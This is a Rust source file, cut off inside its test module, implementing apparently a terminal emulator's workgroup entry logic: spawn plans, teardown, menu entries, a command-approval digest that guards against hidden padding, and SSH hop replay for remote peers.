//! Entering a workgroup (milestone 13y1, Task 3): the pure side. Dispositions and refusals, the
//! spawn plan, the teardown order, the close warning, provenance, the trust question and how a
//! member's command line is made. The app side is `app/workgroup_app.rs`.
//!
//! Citations: `WC` `iTermWorkgroupController.swift`, `WI` `iTermWorkgroupInstance.swift`, `WSS`
//! `WorkgroupSessionSpawner.swift`, `WSC` `iTermWorkgroupSessionConfig.swift`, `WMN`
//! `WorkgroupMenu.swift`, all under `~/gitrepos/iterm2-ref/sources/Workgroups`.

use crate::inert_files::display_text;
use crate::profile::Profile;
use crate::workgroup::{self as wg, Kind, SessionConfig, Source, SplitSettings, ToolbarItem, Workgroup};

/// Marks a workgroup instance id (`WI`'s `instanceIDPrefix`): ITERM_WORKGROUP_ID, logs, saved
/// arrangements and mentions all carry it.
pub const INSTANCE_PREFIX: &str = "wg-";

/// The most members a person enters without being asked (the "above 8 asks" rule, B8).
pub const ASK_ABOVE: usize = 8;

/// A fresh instance id: the prefix and an upper-case UUID (`WI:mintInstanceUniqueIdentifier`).
pub fn mint_instance_id() -> String {
    format!("{INSTANCE_PREFIX}{}", uuid::Uuid::new_v4().hyphenated().to_string().to_uppercase())
}

/// Whether `s` is an id `mint_instance_id` could have made: the only value that may reach a
/// session's environment as ITERM_WORKGROUP_ID (B1).
pub fn valid_instance_id(s: &str) -> bool {
    s.strip_prefix(INSTANCE_PREFIX).is_some_and(|r| r.len() == 36 && r.chars().all(|c| c.is_ascii_digit() || matches!(c, 'A'..='F' | '-')))
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Refusal {
    /// The session is being restored into a workgroup.
    Restoring,
    /// No such workgroup, or one with no root.
    Unusable,
    /// The session is a non-leader member of this instance: only a leader switches workgroups.
    NonLeader(String),
    /// A tmux Integration session whose tmux server is older than 3.2 (`06ceda8db`).
    TmuxTooOld,
}

impl Refusal {
    /// Why the user cannot enter a workgroup, for refusals worth explaining (`06ceda8db`).
    pub fn explanation(&self) -> Option<&'static str> {
        match self {
            Refusal::TmuxTooOld => Some(wg::TMUX_TOO_OLD_TEXT),
            Refusal::Restoring | Refusal::Unusable | Refusal::NonLeader(_) => None,
        }
    }
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Disposition {
    AlreadyEntered,
    Refused(Refusal),
    /// Go ahead; `exit_first` is the instance the leader is switching away from.
    Proceed { exit_first: Option<String> },
}

/// What entering would do (`WC:enterDisposition`, in its order). `current` is (instance id, its
/// workgroup id, this session is its leader).
pub fn disposition(workgroup: Option<&Workgroup>, current: Option<(&str, &str, bool)>, restoring: bool) -> Disposition {
    disposition_tmux(workgroup, current, restoring, false)
}

/// `disposition` including the tmux `< 3.2` check (`06ceda8db`).
pub fn disposition_tmux(workgroup: Option<&Workgroup>, current: Option<(&str, &str, bool)>, restoring: bool, tmux_too_old: bool) -> Disposition {
    if tmux_too_old {
        return Disposition::Refused(Refusal::TmuxTooOld);
    }
    let id = workgroup.map(|w| w.unique_identifier.as_str());
    if let Some((instance, of, leader)) = current {
        if Some(of) == id {
            return Disposition::AlreadyEntered;
        }
        if !leader {
            return Disposition::Refused(Refusal::NonLeader(instance.to_string()));
        }
    }
    if restoring {
        return Disposition::Refused(Refusal::Restoring);
    }
    match workgroup {
        Some(w) if w.root().is_some() => Disposition::Proceed { exit_first: current.map(|(i, ..)| i.to_string()) },
        _ => Disposition::Refused(Refusal::Unusable),
    }
}

/// The menu and triggers enter only from a session in no workgroup and only when entering would
/// go ahead (`WC:canEnterFromUI`, `WC:145-150`).
pub fn can_enter_from_ui(in_workgroup: bool, d: &Disposition) -> bool {
    !in_workgroup && !matches!(d, Disposition::Refused(_))
}

/// Who started an entry; the provenance text records it (`WC:9-22`).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Mechanism {
    Trigger,
    BrowserTrigger,
    Menu,
    Onboarding,
    /// A saved window brought the instance back (Task 9).
    Restore,
}

impl Mechanism {
    pub fn provenance(self, session: &str) -> String {
        match self {
            Mechanism::Trigger => format!("A trigger in session {session} entered this workgroup."),
            Mechanism::BrowserTrigger => format!("A browser trigger in session {session} entered this workgroup."),
            Mechanism::Menu => format!("The user entered this workgroup from the Workgroups menu in session {session}."),
            Mechanism::Onboarding => format!("The user entered this workgroup by accepting the Claude Code onboarding prompt in session {session}."),
            Mechanism::Restore => RESTORED_PROVENANCE.to_string(),
        }
    }

    #[allow(clippy::wrong_self_convention)] // the name follows the iTerm2 method it ports
    fn from_trigger(self) -> bool {
        matches!(self, Mechanism::Trigger | Mechanism::BrowserTrigger)
    }
}

/// The provenance of an instance a saved window brought back (`WC:adopt`).
pub const RESTORED_PROVENANCE: &str = "Restored from a saved window arrangement at launch.";

/// One session to start, in the order iTerm2 starts them (`WI:811-900`, `WSS:60-140`).
#[derive(Clone, Debug, PartialEq)]
pub enum SpawnStep {
    Peer { config: String },
    Split { config: String, parent: String, vertical: bool, before: bool, fraction: f64 },
    Tab { config: String, parent: String },
}

/// The peers of the root first, then the splits and tabs depth first in stored order; a host's own
/// peers follow the host.
pub fn spawn_plan(w: &Workgroup) -> Vec<SpawnStep> {
    fn walk(w: &Workgroup, parent: &str, out: &mut Vec<SpawnStep>) {
        let kids = w.children(parent);
        for k in kids.iter().filter(|k| matches!(k.kind, Kind::Peer)) {
            out.push(SpawnStep::Peer { config: k.unique_identifier.clone() });
        }
        for k in kids {
            let config = k.unique_identifier.clone();
            match &k.kind {
                Kind::Split(s) => {
                    let (vertical, before) = split_arguments(s);
                    out.push(SpawnStep::Split { config: config.clone(), parent: parent.to_string(), vertical, before, fraction: s.location });
                }
                Kind::Tab => out.push(SpawnStep::Tab { config: config.clone(), parent: parent.to_string() }),
                Kind::Root | Kind::Peer => continue,
            }
            walk(w, &config, out);
        }
    }
    let mut out = Vec::new();
    if let Some(root) = w.root() {
        walk(w, &root.unique_identifier, &mut out);
    }
    out
}

/// (vertical, before) of a split (`WSS:173-200`): a vertical divider puts the panes side by side,
/// and the leading or top side puts the new pane first.
pub fn split_arguments(s: &SplitSettings) -> (bool, bool) {
    (s.orientation == wg::Orientation::Vertical, s.side == wg::Side::LeadingOrTop)
}

/// The non-peer members in the order they end (spawn order; the leader is never in it).
pub fn teardown_order(non_peers: &[String]) -> Vec<String> {
    non_peers.to_vec()
}

/// Why a workgroup member cannot be buried (None for any other session). One predicate for every
/// bury entry: the menu, the API, it2 and the keyboard all reach `bury_pane`.
pub fn bury_refusal(is_member: bool) -> Option<&'static str> {
    is_member.then_some("A session in a workgroup cannot be buried. Exit the workgroup first (Shell > Workgroups > Exit Workgroup).")
}

/// What a teardown does with the leader (`WI:666-790`, `restoreMainLeaderToPaneIfNeeded`).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum LeaderFate {
    /// Put back in the slot the shown peer holds, then left running.
    SwapBack,
    /// Closed with the rest: its slot is the closing member's own, or nowhere to put it.
    Close,
    /// Left as it is (it is the one ending, or nothing was shown in its place).
    Stay,
}

/// The leader's fate when the teardown was started by `ending` (None: Exit Workgroup), with `shown`
/// the member in the leader's slot. A closing member that is the shown one is the pane whose own tab
/// or window is closing, so the leader is never revealed into it (iTerm2's guard
/// `activeSession !== terminating`); it goes with the group instead of being stranded hidden.
pub fn leader_fate(ending: Option<crate::layout::PaneId>, leader: crate::layout::PaneId, shown: Option<crate::layout::PaneId>) -> LeaderFate {
    match (ending, shown) {
        (Some(e), _) if e == leader => LeaderFate::Stay,
        (Some(e), Some(s)) if e == s && s != leader => LeaderFate::Close,
        (_, Some(s)) if s != leader => LeaderFate::SwapBack,
        _ => LeaderFate::Stay,
    }
}

/// The close confirmation's extra line (`WI:171-195`): each group is (workgroup name, live members
/// that would close beyond those already closing).
pub fn close_warning(groups: &[(String, usize)]) -> Option<String> {
    let groups: Vec<&(String, usize)> = groups.iter().filter(|g| g.1 > 0).collect();
    let extra: usize = groups.iter().map(|g| g.1).sum();
    match groups.as_slice() {
        [] => None,
        [one] => Some(format!("This will also exit the workgroup \u{201c}{}\u{201d} and close {extra} other sessions.", display_text(&one.0, 128, false))),
        many => Some(format!("This will also exit {} workgroups and close {extra} other sessions.", many.len())),
    }
}

/// Whether entering asks the person first. Only the person's own workgroup entered by the person
/// runs unasked (the trust ruling); an import of any kind, a trigger, and a workgroup of more than
/// eight members ask (P3, B8).
pub fn needs_ask(source: Source, how: Mechanism, members: usize) -> bool {
    !source.is_person() || how.from_trigger() || members > ASK_ABOVE
}

/// The entry question's buttons, left to right: Return presses the first, so the default is Cancel.
pub const ASK_LABELS: [&str; 2] = [crate::api_auth::CANCEL, "Enter"];
/// The restore question's buttons: the same places, so Return still cancels.
pub const RESTORE_LABELS: [&str; 2] = [crate::api_auth::CANCEL, "Restore"];
/// The button that enters (by an explicit click or its access key only).
pub const ASK_ENTER: usize = 1;

/// What a Usage item with no command of its own runs (`run_usage`: claude.exe on the path, hidden, every
/// interval), as the question shows it and the approval holds it (final review minor 5).
pub const BUILTIN_USAGE: &str = "claude -p /usage";

/// The profile a member starts with, as the question shows it and the approval seals it (final review
/// minor 4): its name, the command it runs when the member has none (Custom Command other than No) and
/// its Initial Text.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct MemberProfile {
    pub name: String,
    pub command: String,
    pub initial_text: String,
}

impl MemberProfile {
    pub fn of(p: &Profile) -> MemberProfile {
        let custom = p.string("Custom Command");
        let command = match custom.as_str() {
            "" | "No" => String::new(),
            "Yes" => p.string("Command"),
            other if p.string("Command").trim().is_empty() => other.to_string(),
            other => format!("{other}: {}", p.string("Command")),
        };
        MemberProfile { name: p.name(), command, initial_text: p.string("Initial Text") }
    }
}

/// The profile a member's `profile_guid` starts it with (the default profile for none or a missing
/// one), as `spawn_member` resolves it.
pub type Profiles<'a> = &'a dyn Fn(Option<&str>) -> MemberProfile;

/// Every command one member can run, by what runs it: its own command, its per-file command (Diff
/// restarts), each AI Usage item's custom command, and what it starts with: its profile (named, with
/// that profile's command and Initial Text, from `profiles`) and its URL. The ONE list: the entry
/// question shows it, the approval seals it and every runner takes its command from it (`approved`).
pub fn run_items(s: &SessionConfig, profiles: Profiles) -> Vec<(&'static str, String)> {
    let mut out = Vec::new();
    if !s.command.trim().is_empty() {
        out.push(("command", s.command.clone()));
    }
    let profile = profiles(s.profile_guid.as_deref());
    out.push(("profile", profile.name));
    if !profile.command.trim().is_empty() {
        out.push(("profile command", profile.command));
    }
    if !profile.initial_text.is_empty() {
        out.push(("profile initial text", profile.initial_text));
    }
    if !s.url_string.is_empty() {
        out.push(("url", s.url_string.clone()));
    }
    if !s.per_file_command.trim().is_empty() {
        out.push(("file command", s.per_file_command.clone()));
    }
    for item in &s.toolbar_items {
        if let ToolbarItem::Usage { command, .. } = item {
            out.push(("usage command", if command.trim().is_empty() { BUILTIN_USAGE.to_string() } else { command.trim().to_string() }));
        }
    }
    out
}

/// What the person answered for (or owns), made when the question is answered and kept with the answer:
/// the commands of `run_items` and the digest of exactly that text. A runner compares the command it is
/// about to start with THIS, never with the live workgroup, and an entry refuses a workgroup whose digest
/// is not the one the answer was for.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Approved {
    digest: String,
    commands: std::collections::HashSet<String>,
}

impl Approved {
    pub fn of(w: &Workgroup, profiles: Profiles) -> Approved {
        let list: Vec<(String, String)> = w.sessions.iter().flat_map(|s| run_items(s, profiles).into_iter().map(|(what, t)| (format!("{}:{what}", s.unique_identifier), t))).collect();
        // What a runner may start is a command item; the profile and URL items are sealed, never a command.
        let runs = [":command", ":file command", ":usage command"];
        let commands = list.iter().filter(|(k, _)| runs.iter().any(|r| k.ends_with(r))).map(|(_, t)| t.clone()).collect();
        Approved { digest: digest_of(&list), commands }
    }

    /// The SHA-256 of the shown commands, hex.
    pub fn digest(&self) -> &str {
        &self.digest
    }

    /// Whether `command` was among the commands shown (no command is nothing to run).
    pub fn allows(&self, command: &str) -> bool {
        let c = command.trim();
        c.is_empty() || self.commands.contains(c) || self.commands.contains(command)
    }

    /// Whether `w`, with the profiles as they are now, is the workgroup the answer was for.
    pub fn matches(&self, w: &Workgroup, profiles: Profiles) -> bool {
        Approved::of(w, profiles).digest == self.digest
    }
}

/// Why an answered entry did not start: the saved workgroup's commands are not the ones the answer was for.
pub const CHANGED_SINCE_ASKED: &str = "That workgroup changed after it was shown, so it was not started.";

/// The workgroup an answered entry runs. The answer's stored digest is compared with the digest of what
/// is about to run: the saved workgroup as it is NOW (`current`, None once deleted), not the copy the
/// question carried, with its members' profiles as they are now, so a command, a URL or a profile's
/// command changed after the answer is refused.
pub fn to_enter(approved: &Approved, carried: &Workgroup, current: Option<&Workgroup>, profiles: Profiles) -> Result<Workgroup, &'static str> {
    let now = current.filter(|c| c.unique_identifier == carried.unique_identifier).ok_or(CHANGED_SINCE_ASKED)?;
    if approved.matches(now, profiles) { Ok(now.clone()) } else { Err(CHANGED_SINCE_ASKED) }
}

fn digest_of(list: &[(String, String)]) -> String {
    use sha2::{Digest, Sha256};
    let mut h = Sha256::new();
    for (k, t) in list {
        h.update((k.len() as u64).to_le_bytes());
        h.update(k.as_bytes());
        h.update((t.len() as u64).to_le_bytes());
        h.update(t.as_bytes());
    }
    h.finalize().iter().map(|b| format!("{b:02x}")).collect()
}

/// The question's heading and body: who is asking, and every command exactly as it would run, made
/// inert (no bidi override can disguise one).
/// Whole commands only: None when the text would pass `ASK_ROOM` (the question cannot show it all,
/// so it is not offered; Trust it in Settings after reading it there).
pub fn ask_text(w: &Workgroup, how: Mechanism, profiles: Profiles) -> Option<(String, String)> {
    let verb = if how == Mechanism::Restore { "Restore" } else { "Enter" };
    let heading = format!("{verb} the workgroup \u{201c}{}\u{201d}?", display_text(wg::display_name(w), 128, false));
    let mut body = String::new();
    body.push_str(match how {
        Mechanism::Trigger | Mechanism::BrowserTrigger => "A trigger wants to enter this workgroup.",
        Mechanism::Restore => "A saved window brought this workgroup back, but you have not answered for its commands (it came from an import or another settings source, or a command changed).",
        _ => "Entering starts a session for each member.",
    });
    body.push_str(&format!(" It has {} members. These commands will run:\n", w.sessions.len()));
    for s in &w.sessions {
        body.push_str(&format!("\n{}: ", role(s)));
        let opens = s.command.is_empty() && !s.url_string.is_empty();
        match (s.command.is_empty(), s.url_string.is_empty()) {
            (true, true) => body.push_str("the profile's own shell"),
            (true, false) => body.push_str(&format!("opens {}", visible_runs(&display_text(&s.url_string, usize::MAX, false)))),
            _ => body.push_str(&visible_runs(&display_text(&s.command, usize::MAX, false))),
        }
        for (what, text) in run_items(s, profiles).into_iter().filter(|(w, _)| *w != "command" && !(opens && *w == "url")) {
            body.push_str(&format!("\n    {what}: {}", visible_runs(&display_text(&text, usize::MAX, false))));
        }
    }
    (body.chars().count() <= ASK_ROOM).then_some((heading, body))
}

/// The most characters the question's body holds, every command whole.
pub const ASK_ROOM: usize = 6000;

/// `text` with every run of four or more blanks written as "[N spaces]" and every space that is not
/// a plain U+0020 (NBSP, the en and em spaces, the narrow and ideographic ones, a tab) written as
/// its own "[U+XXXX]", so padding of any kind cannot push part of a command out of sight.
fn visible_runs(text: &str) -> String {
    let mut out = String::new();
    let mut run: Vec<char> = Vec::new();
    let flush = |out: &mut String, run: &mut Vec<char>| {
        if run.len() >= 4 {
            out.push_str(&format!(" [{} spaces] ", run.len()));
        } else {
            for &c in run.iter() {
                if c == ' ' {
                    out.push(' ');
                } else {
                    out.push_str(&format!("[U+{:04X}]", c as u32));
                }
            }
        }
        run.clear();
    };
    for c in text.chars() {
        if c.is_whitespace() {
            run.push(c);
        } else {
            flush(&mut out, &mut run);
            out.push(c);
        }
    }
    flush(&mut out, &mut run);
    out
}

fn role(s: &SessionConfig) -> String {
    let name = display_text(&s.display_name, 64, false);
    if !name.is_empty() {
        return name;
    }
    match s.kind {
        Kind::Root => "Main session".into(),
        Kind::Peer => "Peer".into(),
        Kind::Split(_) => "Split".into(),
        Kind::Tab => "Tab".into(),
    }
}

/// A member profile: a copy with the member's URL as `Initial URL` when the profile is a Browser
/// one and the URL is a valid template (seeding `about:blank`, `WSC.initialURLString`) or one a
/// saved arrangement may keep (S1); anything else is the profile as is.
pub fn member_profile(profile: &Profile, url_string: &str) -> Profile {
    let mut p = profile.clone();
    if crate::browser::is_browser(&p.string("Custom Command")) {
        if matches!(crate::workgroup::BrowserUrlBinding::parse(url_string), crate::workgroup::TemplateParse::Template(_)) {
            p.set("Initial URL", toml::Value::String("about:blank".into()));
        } else if let Some(url) = (!url_string.is_empty()).then(|| crate::browser::arrangement_url(url_string)).flatten() {
            p.set("Initial URL", toml::Value::String(url));
        }
    }
    p
}

/// How a member starts.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Plan {
    /// No command: the profile's own shell.
    Profile,
    /// A command with no expression, started as a profile's command is.
    Line(String),
    /// A command that held `\(gitBase)`: the person's template split into arguments first, then the
    /// base put inside its own token, so a value is always exactly one argument (B4).
    Argv(Vec<String>),
}

/// The longest base ref a command takes.
const MAX_BASE: usize = 256;

/// A base ref a command may take (B4): not empty, not an option, no control character, not blank.
pub fn base_ok(base: &str) -> bool {
    !base.trim().is_empty() && !base.starts_with('-') && base.chars().count() <= MAX_BASE && !base.chars().any(char::is_control)
}

/// The plan for a member's command with `git_base` for `\(gitBase)`. An error is the banner text.
pub fn command_plan(template: &str, git_base: &str) -> Result<Plan, String> {
    if template.trim().is_empty() {
        return Ok(Plan::Profile);
    }
    if !template.contains("\\(") {
        return Ok(Plan::Line(template.to_string()));
    }
    if template.contains("\\(gitBase)") && !base_ok(git_base) {
        return Err("The base for this workgroup's command is not a usable name, so nothing started.".to_string());
    }
    let tokens: Vec<String> = crate::semantic::split_command_line(template).into_iter().map(|t| t.replace("\\(gitBase)", git_base)).collect();
    if tokens.is_empty() || tokens.iter().any(|t| t.contains("\\(")) {
        return Err("A workgroup command uses an expression Termurion does not run here, so nothing started.".to_string());
    }
    Ok(Plan::Argv(tokens))
}

/// Why a member that is not a Diff member does not start git.
pub const GIT_ONLY_IN_DIFF: &str = "A workgroup starts git only in a Diff member, where Termurion checks the repository first, so this member did not start.";

/// THE refusal of git for a program a workgroup member starts outside `git_state::pane_line` (a
/// regular member's command, a Code Review member's review command): git by the name as written (any
/// case, a path, Git for Windows' dashed `git-<sub>`) or by the file the name resolves to. A git launch
/// needs the repository's verdict (`git_state::launch`), which only a Diff member has.
pub fn refuse_git(named: &std::path::Path, found: Option<&std::path::Path>) -> Result<(), String> {
    if crate::git_state::is_git(named) || found.is_some_and(crate::git_state::is_git) {
        return Err(GIT_ONLY_IN_DIFF.to_string());
    }
    Ok(())
}

/// A member's command line from its plan (not a Diff member: those run through `git_state::pane_line`).
/// `resolve` finds a program on the PATH. git (by name, path, or a name that resolves to it), in a line or
/// an argument vector, is refused: a git launch needs the repository's verdict (`git_state::launch`).
pub fn member_line(plan: Plan, resolve: &dyn Fn(&std::path::Path) -> Option<std::path::PathBuf>) -> Result<Option<String>, String> {
    let program = match &plan {
        Plan::Profile => return Ok(None),
        Plan::Line(l) => crate::semantic::split_command_line(l).into_iter().next().unwrap_or_default(),
        Plan::Argv(argv) => argv[0].clone(),
    };
    let named = std::path::Path::new(&program);
    let found = resolve(named);
    refuse_git(named, found.as_deref())?;
    match plan {
        Plan::Profile => Ok(None),
        Plan::Line(l) => Ok(Some(l)),
        Plan::Argv(argv) => {
            let program = found.ok_or("A member's program was not found, so it did not start.")?;
            argv_line(&program, &argv[1..]).map(Some)
        }
    }
}

/// The command line for a program Termurion resolved and its arguments, made with CreateProcess's
/// rules. A batch file never gets an argument cmd.exe would read as syntax.
pub fn argv_line(program: &std::path::Path, args: &[String]) -> Result<String, String> {
    // Anything cmd.exe parses (cmd itself, a .cmd or .bat) must not get an argument it reads as syntax (13r).
    if crate::semantic::is_batch(program) && args.iter().any(|a| crate::semantic::batch_unsafe(a) || a.contains('!')) {
        return Err(crate::semantic::CMD_REFUSED.to_string());
    }
    let mut line = String::new();
    crate::ssh_probe::quote_arg(&program.to_string_lossy(), &mut line);
    for a in args {
        line.push(' ');
        crate::ssh_probe::quote_arg(a, &mut line);
    }
    Ok(line)
}

/// A Shell > Workgroups entry.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct MenuEntry {
    pub id: String,
    pub label: String,
    pub enabled: bool,
    pub checked: bool,
}

/// The id prefix of an entry's menu id.
pub const MENU_ID: &str = "workgroup:";

/// The entries above the separator (`WMN:40-110`): "Untitled" for an empty name, disabled with no
/// current session or in any workgroup, the current workgroup's checked. `current` is the focused
/// session's instance.
pub fn menu_entries(list: &[Workgroup], current: Option<(&str, &str, bool)>, has_session: bool, restoring: bool) -> Vec<MenuEntry> {
    menu_entries_with_tmux(list, current, has_session, restoring, false)
}

pub fn menu_entries_with_tmux(list: &[Workgroup], current: Option<(&str, &str, bool)>, has_session: bool, restoring: bool, tmux_too_old: bool) -> Vec<MenuEntry> {
    list.iter()
        .map(|w| {
            let shown = display_text(&w.name, 128, false);
            let label = if shown.is_empty() { "Untitled".to_string() } else { shown };
            let d = disposition_tmux(Some(w), current, restoring, tmux_too_old);
            MenuEntry { id: format!("{MENU_ID}{}", w.unique_identifier), label: label.replace('&', "&&"), enabled: has_session && can_enter_from_ui(current.is_some(), &d), checked: current.is_some_and(|(_, of, _)| of == w.unique_identifier) }
        })
        .collect()
}

// ---- Remote Workgroup Peers (Phase 6) ----

/// Rebuilds `sshargs` with its options and destination kept, replacing any trailing remote
/// command with `replacement` as one shell-quoted word (`ParsedSSHArguments.sshargs`).
pub fn sshargs_replacing_command(sshargs: &str, bool_args: &str, replacement: Option<&str>) -> String {
    let args = crate::ssh_args::shell_words(sshargs);
    let mut kept: Vec<String> = Vec::new();
    let mut has_dest = false;
    let mut options_allowed = true;
    let mut i = 0;
    while i < args.len() {
        let arg = &args[i];
        i += 1;
        if has_dest && !arg.starts_with('-') {
            break;
        }
        if options_allowed && arg.starts_with('-') {
            if arg == "--" {
                options_allowed = false;
                continue;
            }
            kept.push(arg.clone());
            let letters: Vec<char> = arg.chars().skip(1).collect();
            if !letters.is_empty() && letters.len() == 1 && !letters.iter().any(|c| bool_args.contains(*c)) {
                if let Some(val) = args.get(i) {
                    kept.push(val.clone());
                    i += 1;
                }
            }
            continue;
        }
        if !has_dest {
            has_dest = true;
            kept.push(arg.clone());
        } else {
            break;
        }
    }
    if let Some(cmd) = replacement.filter(|c| !c.is_empty()) {
        kept.push(cmd.to_string());
    }
    kept.iter().map(|w| crate::ssh_args::quote_posix(w)).collect::<Vec<_>>().join(" ")
}

/// Builds the POSIX script run on the final remote hop for SSH-jump peer launches (`peerShellScript`):
/// augments `PATH` with `~/.iterm2/bin` and probes the interactive login shell's `PATH` before exec.
pub fn peer_shell_script(command: &str) -> String {
    let mut s = String::from(
        "PATH=\"$HOME/.iterm2/bin:$PATH\"\n\
         case \"${SHELL:-}\" in\n\
         \t*/zsh|*/bash|*/ksh|*/mksh)\n\
         \t\t_it2_p=$(\"$SHELL\" -lic 'printf %s \"$PATH\"' 2>/dev/null)\n\
         \t\t[ -n \"$_it2_p\" ] && PATH=\"$HOME/.iterm2/bin:$_it2_p\"\n\
         \t\t;;\n\
         esac\n\
         export PATH\n",
    );
    if command.trim().is_empty() {
        s.push_str("exec \"${SHELL:-/bin/sh}\" -l\n");
    } else {
        s.push_str("exec /bin/sh -c ");
        s.push_str(&crate::ssh_args::quote_posix(command));
        s.push('\n');
    }
    s
}

/// Wraps `peer_shell_script` into `/bin/sh -c '...'` for the final SSH hop's remote command
/// (`WorkgroupRemoteHost.peerRemoteCommand`).
pub fn peer_remote_command(command: &str) -> String {
    use base64::{Engine, engine::general_purpose::STANDARD};
    let encoded = STANDARD.encode(peer_shell_script(command).as_bytes());
    let inner = format!("eval \"$(printf '%s' {encoded} | (base64 -d 2>/dev/null || base64 -D))\"");
    format!("/bin/sh -c {}", crate::ssh_args::quote_posix(&inner))
}

/// One SSH hop replayed when launching a remote peer without an active framer pane channel.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RemoteHop {
    pub sshargs: String,
    pub initial_directory: Option<String>,
    pub boolargs: String,
}

/// Complete multi-hop SSH plan built by `WorkgroupRemoteHost::launch_plan`.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RemoteLaunchPlan {
    pub jumps: Vec<RemoteHop>,
    pub first_hop_arguments: String,
}

/// The SSH connection chain and remote working directory captured from a remote workgroup leader
/// (`WorkgroupRemoteHost`).
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct WorkgroupRemoteHost {
    pub hops: Vec<RemoteHop>,
    pub directory: Option<String>,
}

impl WorkgroupRemoteHost {
    /// Builds a `WorkgroupRemoteHost` from a framing conductor chain (`sequence`).
    pub fn from_conductor(c: &crate::conductor::Conductor, directory: Option<String>) -> Option<Self> {
        let seq = c.sequence();
        if seq.is_empty() {
            return None;
        }
        let hops = seq
            .into_iter()
            .map(|r| RemoteHop {
                sshargs: r.sshargs,
                initial_directory: r.initial_directory,
                boolargs: r.boolargs,
            })
            .collect();
        Some(Self { hops, directory })
    }

    /// Replays every earlier hop as-is and puts `peer_remote_command` + `self.directory` on the last hop.
    pub fn launch_plan(&self, remote_command: &str) -> Option<RemoteLaunchPlan> {
        if self.hops.is_empty() {
            return None;
        }
        let remote_cmd = peer_remote_command(remote_command);
        let last = self.hops.len() - 1;
        let mut jumps = Vec::with_capacity(self.hops.len());
        for (i, hop) in self.hops.iter().enumerate() {
            let sshargs = if i == last {
                sshargs_replacing_command(&hop.sshargs, &hop.boolargs, Some(&remote_cmd))
            } else {
                sshargs_replacing_command(&hop.sshargs, &hop.boolargs, None)
            };
            let initial_directory = if i == last { self.directory.clone() } else { hop.initial_directory.clone() };
            jumps.push(RemoteHop {
                sshargs,
                initial_directory,
                boolargs: hop.boolargs.clone(),
            });
        }
        let first_hop_arguments = jumps[0].sshargs.clone();
        Some(RemoteLaunchPlan { jumps, first_hop_arguments })
    }
}

/// Whether no peer may be made on the host of the framing conductor `c` (iTerm2 47098c584): its
/// first hop's arguments were not bound here, or a peer that must connect by itself (the framer is
/// resynchronizing) would replay a hop nothing vouches for. A restored or recovered connection
/// keeps framer panes, which run no ssh here.
pub fn peer_host_unreachable(c: &crate::conductor::Conductor) -> bool {
    let first = c.outermost();
    (!first.setup.claim.arguments_are_bound() && !first.claim_lost) || (c.waiting_to_resync && c.reconnect_hops().map(|h| h.len()) != Some(c.sequence().len()))
}

/// Leader session kind for choosing where outside peers start (`WorkgroupPeerStartingDirectory.LeaderKind`, `4178cc858`).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum LeaderKind {
    /// A shell on this computer (including one running plain ssh).
    LocalShell,
    /// A session reached through SSH Integration (including tmux panes on that host).
    SshIntegration,
    /// A tmux integration pane whose server runs on this computer.
    TmuxLocalServer,
    /// A tmux integration pane whose server is on another machine, or not yet known to be local.
    TmuxOtherServer,
}

/// Where a session that a workgroup opens beside its leader starts (`WorkgroupPeerStartingDirectory`, `4178cc858`).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum WorkgroupPeerStartingDirectory {
    /// On this computer, in the leader's current directory.
    LeadersCurrentDirectory,
    /// On the leader's remote host, in the leader's directory there.
    LeadersDirectoryOnHost,
    /// On this computer, in the user's home directory.
    HomeDirectory,
}

impl WorkgroupPeerStartingDirectory {
    /// Classifies the leader. SSH Integration comes first: a tmux integration pane reached
    /// through it is on the host too.
    pub fn leader_kind(has_remote_host: bool, is_tmux_client: bool, tmux_server_known_to_be_local: bool) -> LeaderKind {
        if has_remote_host {
            return LeaderKind::SshIntegration;
        }
        if is_tmux_client {
            return if tmux_server_known_to_be_local { LeaderKind::TmuxLocalServer } else { LeaderKind::TmuxOtherServer };
        }
        LeaderKind::LocalShell
    }

    pub fn for_leader(kind: LeaderKind) -> Self {
        Self::from(kind)
    }
}

impl From<LeaderKind> for WorkgroupPeerStartingDirectory {
    fn from(kind: LeaderKind) -> Self {
        match kind {
            LeaderKind::LocalShell | LeaderKind::TmuxLocalServer => Self::LeadersCurrentDirectory,
            LeaderKind::SshIntegration => Self::LeadersDirectoryOnHost,
            LeaderKind::TmuxOtherServer => Self::HomeDirectory,
        }
    }
}

/// How a workgroup peer starts when its leader lives locally or on a remote SSH host.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum PeerLaunchRoute {
    Local,
    FramerPane {
        host_pane: crate::layout::PaneId,
        conductor_guid: String,
        cwd: String,
        command: String,
    },
    SshJumps(RemoteLaunchPlan),
    /// The leader's host can't be reached again (`peer_host_unreachable`): no peer, here or there.
    Refused,
}

/// Decides how a peer should start given the leader's framing conductor and SSH hop state:
/// prefers `PANE_CHANNEL` (`FramerPane`) when framing and not awaiting resync, else `WorkgroupRemoteHost`
/// hop replay (`SshJumps`), else local execution.
pub fn choose_peer_route(
    leader_framing: Option<(crate::layout::PaneId, String)>,
    leader_remote_host: Option<&WorkgroupRemoteHost>,
    framer_resyncing: bool,
    remote_dir: Option<&str>,
    command: &str,
) -> PeerLaunchRoute {
    if let Some((host_pane, conductor_guid)) = leader_framing
        && !framer_resyncing
    {
        return PeerLaunchRoute::FramerPane {
            host_pane,
            conductor_guid,
            cwd: remote_dir.filter(|d| !d.trim().is_empty()).unwrap_or("$HOME").to_string(),
            command: command.to_string(),
        };
    }
    if let Some(plan) = leader_remote_host.and_then(|rh| rh.launch_plan(command)) {
        return PeerLaunchRoute::SshJumps(plan);
    }
    PeerLaunchRoute::Local
}

#[cfg(test)]
mod tests {

    /// An imported workgroup's AI Usage command is in the entry question, and the approval made at the
    /// answer lists exactly what the question showed.
    #[test]
    fn every_command_is_in_the_question() {
        use crate::workgroup::UsageProvider;
        let mut s = wg::presets::coding_agent_plus_diff().sessions.remove(0);
